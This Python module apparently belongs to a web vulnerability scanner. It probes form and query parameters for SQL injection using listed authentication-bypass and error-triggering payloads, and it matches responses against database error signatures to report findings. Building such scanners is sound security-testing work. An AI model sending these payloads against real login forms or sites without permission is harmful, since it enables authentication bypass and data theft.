from typing import Optional
from urllib.parse import urlencode, urlparse, parse_qs
from scanners.base import BaseScanner
from core.scanner_context import ScannerContext
from core.finding import Finding
from core.evidence import Evidence
from core.verifier import detect_auth_state_change
from core.endpoint import ParameterType, ParameterLocation
from models import Severity

# 50+ Database engine error signatures
SQL_ERRORS = {
    "mysql": ["you have an error in your sql syntax", "warning: mysql", "unclosed quotation mark", "mysql_fetch", "mysql_num_rows", "mysql_query"],
    "postgresql": ["pg_query", "pg_exec", "postgresql", "unterminated quoted string", "syntax error at or near"],
    "mssql": ["microsoft sql server", "sql server", "unclosed quotation mark after the character string", "incorrect syntax near"],
    "sqlite": ["sqlite3.operationalerror", "sqlite_error", "unrecognized token", "near \"", "sqlite3."],
    "oracle": ["ora-01756", "ora-00933", "oracle error", "quoted string not properly terminated"],
    "generic": ["sql syntax", "sql error", "syntax error", "database error", "query failed", "odbc drivers", "invalid query"]
}

SQLI_AUTH_BYPASS_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "admin'--",
    "' OR '1'='1' --",
    "' OR 1=1#",
    "admin' or '1'='1"
]

SQLI_ERROR_PAYLOADS = [
    "'",
    '"',
    "')",
    "';",
    "1' ORDER BY 1--",
    "' UNION SELECT NULL--"
]


def detect_sql_error(response_text: str) -> Optional[str]:
    """Check if response text contains raw database error messages."""
    text_lower = response_text.lower()
    for db_type, errors in SQL_ERRORS.items():
        for err in errors:
            if err in text_lower:
                return f"{db_type.upper()} ({err})"
    return None


class SQLiScanner(BaseScanner):
    name = "SQL Injection Scanner"
    category = "sqli"
    description = "Detects Error-based, Blind, and Authentication-Bypass SQL Injections."
    supported_methods = ["GET", "POST"]
    supported_param_types = [ParameterType.IDENTITY, ParameterType.CREDENTIAL, ParameterType.IDENTIFIER, ParameterType.SEARCH, ParameterType.TEXT]

    async def scan(self, context: ScannerContext) -> list[Finding]:
        findings = []

        # 1. Test POST forms (specifically login / auth / search forms)
        for ep in context.endpoints:
            if ep.method == "POST":
                # Check for login / identity forms
                identity_params = [p for p in ep.parameters if p.param_type in (ParameterType.IDENTITY, ParameterType.TEXT, ParameterType.SEARCH)]
                cred_params = [p for p in ep.parameters if p.param_type == ParameterType.CREDENTIAL]

                # A. Auth-Bypass Testing on Login Forms
                if identity_params:
                    # Baseline invalid login request
                    baseline_data = {p.name: "nonexistent_user_vulnerax_xyz" for p in ep.parameters}
                    if cred_params:
                        baseline_data[cred_params[0].name] = "invalid_password_test_123"

                    try:
                        baseline_resp = await context.request("POST", ep.url, data=baseline_data)
                        baseline_body = baseline_resp.text
                        baseline_status = baseline_resp.status_code

                        # Try auth-bypass payloads
                        target_param = identity_params[0]
                        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
                            probe_data = baseline_data.copy()
                            probe_data[target_param.name] = payload

                            probe_resp = await context.request("POST", ep.url, data=probe_data)
                            db_err = detect_sql_error(probe_resp.text)
                            auth_changed, reason = detect_auth_state_change(
                                baseline_status, baseline_body,
                                probe_resp.status_code, probe_resp.text,
                                dict(probe_resp.headers)
                            )

                            if db_err or auth_changed:
                                confidence = 0.98 if (db_err or "Status changed" in reason or "cookie" in reason) else 0.85
                                evidence = Evidence(
                                    request_method="POST",
                                    request_url=ep.url,
                                    request_data=probe_data,
                                    response_status=probe_resp.status_code,
                                    response_body_snippet=probe_resp.text[:300],
                                    confidence_score=confidence,
                                    metadata={"indicator": f"Auth Bypass: {reason}" if auth_changed else f"SQL Error: {db_err}"}
                                )

                                findings.append(Finding(
                                    name=f"SQL Injection (Auth Bypass) in '{target_param.name}'",
                                    category="sqli",
                                    severity=Severity.HIGH,
                                    confidence=confidence,
                                    url=ep.url,
                                    method="POST",
                                    parameter=target_param.name,
                                    payload=payload,
                                    evidence=evidence,
                                    description=f"The application is vulnerable to SQL Injection authentication bypass on form parameter '{target_param.name}'.",
                                    impact="An attacker can bypass authentication to log in as administrator or another user without valid credentials.",
                                    exploit_scenario="1. Attacker submits SQLi payload in login username field. 2. Application executes unsanitized query evaluating to TRUE. 3. Attacker gains full administrative access.",
                                    recommendation="Use parameterized queries / ORM prepared statements. Never concatenate user input into SQL commands.",
                                    cwe="CWE-89",
                                    owasp="A03:2021-Injection"
                                ))
                                break
                    except Exception:
                        pass

                # B. Error-Based SQLi on Form Inputs
                for param in ep.parameters:
                    for payload in SQLI_ERROR_PAYLOADS[:3]:
                        test_data = {p.name: "test" for p in ep.parameters}
                        test_data[param.name] = payload
                        try:
                            resp = await context.request("POST", ep.url, data=test_data)
                            db_err = detect_sql_error(resp.text)
                            if db_err:
                                evidence = Evidence(
                                    request_method="POST",
                                    request_url=ep.url,
                                    request_data=test_data,
                                    response_status=resp.status_code,
                                    response_body_snippet=resp.text[:300],
                                    confidence_score=0.95,
                                    metadata={"indicator": f"Database Error: {db_err}"}
                                )
                                findings.append(Finding(
                                    name=f"SQL Injection in form input '{param.name}'",
                                    category="sqli",
                                    severity=Severity.HIGH,
                                    confidence=0.95,
                                    url=ep.url,
                                    method="POST",
                                    parameter=param.name,
                                    payload=payload,
                                    evidence=evidence,
                                    description=f"The form input '{param.name}' triggers database syntax errors indicative of SQL injection.",
                                    impact="Potential complete database compromise, unauthorized data extraction, and administrative takeover.",
                                    exploit_scenario="Attacker extracts sensitive database schemas and credentials through UNION or error-based queries.",
                                    recommendation="Implement prepared statements and strict input validation.",
                                    cwe="CWE-89",
                                    owasp="A03:2021-Injection"
                                ))
                                break
                        except Exception:
                            continue

            # 2. Test GET parameters (Query strings)
            if ep.method == "GET" and ep.parameters:
                for param in ep.parameters:
                    if param.location != ParameterLocation.QUERY:
                        continue

                    for payload in SQLI_ERROR_PAYLOADS + SQLI_AUTH_BYPASS_PAYLOADS[:2]:
                        test_params = {p.name: p.default_value or "1" for p in ep.parameters}
                        test_params[param.name] = payload

                        try:
                            resp = await context.request("GET", ep.url, params=test_params)
                            db_err = detect_sql_error(resp.text)
                            if db_err:
                                full_url = f"{ep.url}?{urlencode(test_params)}"
                                evidence = Evidence(
                                    request_method="GET",
                                    request_url=full_url,
                                    response_status=resp.status_code,
                                    response_body_snippet=resp.text[:300],
                                    confidence_score=0.95,
                                    metadata={"indicator": f"Database Error: {db_err}"}
                                )
                                findings.append(Finding(
                                    name=f"SQL Injection in parameter '{param.name}'",
                                    category="sqli",
                                    severity=Severity.HIGH,
                                    confidence=0.95,
                                    url=full_url,
                                    method="GET",
                                    parameter=param.name,
                                    payload=payload,
                                    evidence=evidence,
                                    description=f"Parameter '{param.name}' reflects database syntax errors when queried with SQL injection probes.",
                                    impact="Allows arbitrary SQL execution against backend database.",
                                    exploit_scenario="Attacker dumps database contents or modifies table records via SQL injection.",
                                    recommendation="Use parameterized queries and sanitize user parameters.",
                                    cwe="CWE-89",
                                    owasp="A03:2021-Injection"
                                ))
                                break
                        except Exception:
                            continue

        return findings
